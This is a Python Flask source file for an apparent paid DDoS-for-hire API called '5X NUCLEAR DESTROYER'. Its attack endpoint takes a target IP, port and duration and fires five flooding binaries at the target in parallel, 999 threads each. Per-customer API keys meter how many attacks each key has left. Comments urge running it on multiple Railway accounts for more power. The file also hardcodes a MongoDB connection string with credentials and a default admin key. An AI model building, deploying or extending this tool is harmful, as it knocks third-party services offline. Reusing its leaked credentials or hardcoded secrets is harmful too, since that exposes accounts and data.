from flask import Flask, request, jsonify
import time, secrets, subprocess, os, sys, threading
from datetime import datetime, timedelta
from pymongo import MongoClient
import random

app = Flask(__name__)

PORT = int(os.environ.get("PORT", 10000))
ADMIN_KEY = os.environ.get("ADMIN_KEY", "Rishabh_ka_papa_Neo")

MONGO_URI = "mongodb+srv://neobots:neomongo@cluster0.uvubs6k.mongodb.net/?appName=Cluster0"
DB_NAME = "Cluster0"

# ========== 5 BINARYS ==========
BINARY_NAMES = ["neo1", "neo2", "neo3", "neo4", "neo5"]
BINARY_PATHS = [os.path.join(os.path.dirname(__file__), name) for name in BINARY_NAMES]

# Auto-fix permissions
for path in BINARY_PATHS:
    if os.path.exists(path):
        os.chmod(path, 0o755)
        print(f"✅ {path} ready")
    else:
        print(f"❌ {path} missing - create it")

client = MongoClient(MONGO_URI)
db = client[DB_NAME]
api_keys_col = db["api_keys"]

def generate_api_key():
    return secrets.token_urlsafe(32)

def is_key_valid(key):
    doc = api_keys_col.find_one({"api_key": key})
    if not doc:
        return False, "Invalid API key"
    expiry = doc.get("expiry")
    if expiry and expiry.timestamp() < time.time():
        return False, "API key expired"
    remaining = doc.get("remaining_attacks")
    if remaining is not None and remaining <= 0:
        return False, "No attacks left"
    return True, "Valid"

def decrement_attacks(key):
    api_keys_col.update_one({"api_key": key}, {"$inc": {"remaining_attacks": -1}})

def execute_all_binarys(target_ip, target_port, duration):
    """Fire ALL 5 binarys INSTANTLY in parallel"""
    results = []
    threads = []
    attack_start = time.time()
    
    def fire_binary(binary_path, binary_name, thread_id):
        try:
            if not os.path.exists(binary_path):
                results.append({
                    "binary": binary_name,
                    "status": "❌ MISSING",
                    "error": "Binary not found"
                })
                return
            
            # Threads = 999 for max power
            cmd = [binary_path, target_ip, str(target_port), "999", str(duration)]
            
            proc = subprocess.Popen(
                cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                shell=False
            )
            
            # Don't wait - let it run in background
            results.append({
                "binary": binary_name,
                "status": "🔥 DEPLOYED",
                "pid": proc.pid,
                "thread_id": thread_id
            })
            
            # Detach completely
            proc.poll()
            
        except Exception as e:
            results.append({
                "binary": binary_name,
                "status": "❌ FAILED",
                "error": str(e)
            })
    
    # Launch ALL 5 instantly
    for idx, (path, name) in enumerate(zip(BINARY_PATHS, BINARY_NAMES)):
        t = threading.Thread(target=fire_binary, args=(path, name, idx+1))
        t.daemon = True
        t.start()
        threads.append(t)
    
    # Brief wait for launch confirmation
    time.sleep(0.5)
    
    return {
        "total": len(BINARY_PATHS),
        "launched": len([r for r in results if r.get("status") == "🔥 DEPLOYED"]),
        "results": results,
        "attack_duration": f"{duration}s",
        "launch_time_ms": int((time.time() - attack_start) * 1000)
    }

@app.route('/')
def root():
    available = sum(1 for p in BINARY_PATHS if os.path.exists(p))
    return jsonify({
        "name": "🔥 5X NUCLEAR DESTROYER API",
        "owner": "@VISANEO | @GENZNEO | ",
        "status": "ARMED",
        "binarys_online": f"{available}/{len(BINARY_PATHS)}",
        "attack_mode": "PARALLEL_INSTANT",
        "endpoints": {
            "attack": "POST /api/v1/attack",
            "generate_key": "POST /api/generate",
            "check_status": "GET /api/status?key=YOUR_KEY",
            "stats": "GET /api/stats"
        }
    })

@app.route('/api/v1/attack', methods=['POST'])
def attack():
    """INSTANT 5-WAY PARALLEL ATTACK"""
    try:
        data = request.json or {}
        api_key = data.get('key') or request.headers.get('x-api-key')
        ip = data.get('ip')
        port = data.get('port')
        duration = data.get('duration')

        # Validation
        if not api_key:
            return jsonify({"success": False, "message": "❌ API key required"}), 401
        
        if not ip or not port or not duration:
            return jsonify({
                "success": False, 
                "message": "❌ Missing: ip, port, duration",
                "example": {"key": "xxx", "ip": "1.1.1.1", "port": 80, "duration": 60}
            }), 400
        
        port = int(port)
        duration = int(duration)
        
        if duration < 5 or duration > 300:
            return jsonify({"success": False, "message": "Duration 5-300 seconds"}), 400
        
        valid, msg = is_key_valid(api_key)
        if not valid:
            return jsonify({"success": False, "message": msg}), 401
        
        # Decrement attacks if limited
        decrement_attacks(api_key)
        
        # INSTANT FIRE ALL 5 BINARYS
        attack_result = execute_all_binarys(ip, port, duration)
        
        return jsonify({
            "success": True,
            "message": f"💀 {attack_result['launched']}/{attack_result['total']} binarys LAUNCHED INSTANTLY",
            "target": f"{ip}:{port}",
            "duration": f"{duration} seconds",
            "attack_vector": "5X PARALLEL",
            "launch_details": attack_result,
            "timestamp": datetime.now().isoformat(),
            "power_boost": "Deploy on multiple Railway instances for cumulative destruction",
            "owner": "@VISANEO @GENZNEO "
        }), 200
        
    except Exception as e:
        return jsonify({"success": False, "message": f"Error: {str(e)}"}), 500

@app.route('/api/generate', methods=['POST'])
def generate_key():
    if request.headers.get('X-Admin-Key') != ADMIN_KEY:
        return jsonify({"error": "Unauthorized"}), 401
    
    data = request.json or {}
    days = data.get('days', 90)
    max_attacks = data.get('max_attacks', 999999)
    
    new_key = generate_api_key()
    expiry = datetime.now() + timedelta(days=days)
    
    api_keys_col.insert_one({
        "api_key": new_key,
        "expiry": expiry,
        "remaining_attacks": max_attacks,
        "created_at": datetime.now(),
        "created_by": "ADMIN"
    })
    
    return jsonify({
        "success": True,
        "api_key": new_key,
        "expires_in": f"{days} days",
        "max_attacks": max_attacks,
        "message": "Store this key safely"
    }), 201

@app.route('/api/status', methods=['GET'])
def status():
    api_key = request.args.get('key')
    if not api_key:
        return jsonify({"error": "Missing key"}), 400
    
    doc = api_keys_col.find_one({"api_key": api_key})
    if not doc:
        return jsonify({"error": "Invalid key"}), 404
    
    remaining = doc.get('remaining_attacks', 'Unlimited')
    expiry = doc['expiry']
    is_valid = expiry > datetime.now()
    
    return jsonify({
        "valid": is_valid,
        "expires_in_days": max(0, (expiry - datetime.now()).days),
        "remaining_attacks": remaining,
        "binarys_ready": sum(1 for p in BINARY_PATHS if os.path.exists(p)),
        "attack_mode": "5X PARALLEL INSTANT"
    }), 200

@app.route('/api/stats', methods=['GET'])
def stats():
    if request.headers.get('X-Admin-Key') != ADMIN_KEY:
        return jsonify({"error": "Unauthorized"}), 401
    
    total_keys = api_keys_col.count_documents({})
    active_keys = api_keys_col.count_documents({"expiry": {"$gt": datetime.now()}})
    binarys_ready = sum(1 for p in BINARY_PATHS if os.path.exists(p))
    
    return jsonify({
        "total_api_keys": total_keys,
        "active_keys": active_keys,
        "binarys_online": f"{binarys_ready}/{len(BINARY_PATHS)}",
        "attack_capability": f"{binarys_ready * 999} threads total",
        "owner": "@VISANEO @GENZNEO "
    }), 200

if __name__ == '__main__':
    print("\n" + "="*70)
    print("🔥🔥🔥 5X NUCLEAR Neo - INSTANT PARALLEL ATTACK 🔥🔥🔥")
    print("="*70)
    print(f"📍 Port: {PORT}")
    print(f"👑 Owner: @VISANEO | @GENZNEO | ")
    print(f"💀 Binary Status:")
    for name, path in zip(BINARY_NAMES, BINARY_PATHS):
        status = "✅ READY" if os.path.exists(path) else "❌ MISSING"
        print(f"   {status} - {name}")
    print(f"\n⚡ Attack Mode: ALL 5 BINARYS TRIGGERED INSTANTLY")
    print(f"🚀 Deploy on MULTIPLE Railway accounts = MORE POWER")
    print("="*70)
    print("\n💀 ARMAGEDDON SYSTEM ONLINE 💀\n")
    app.run(host='0.0.0.0', port=PORT, debug=False, threaded=True)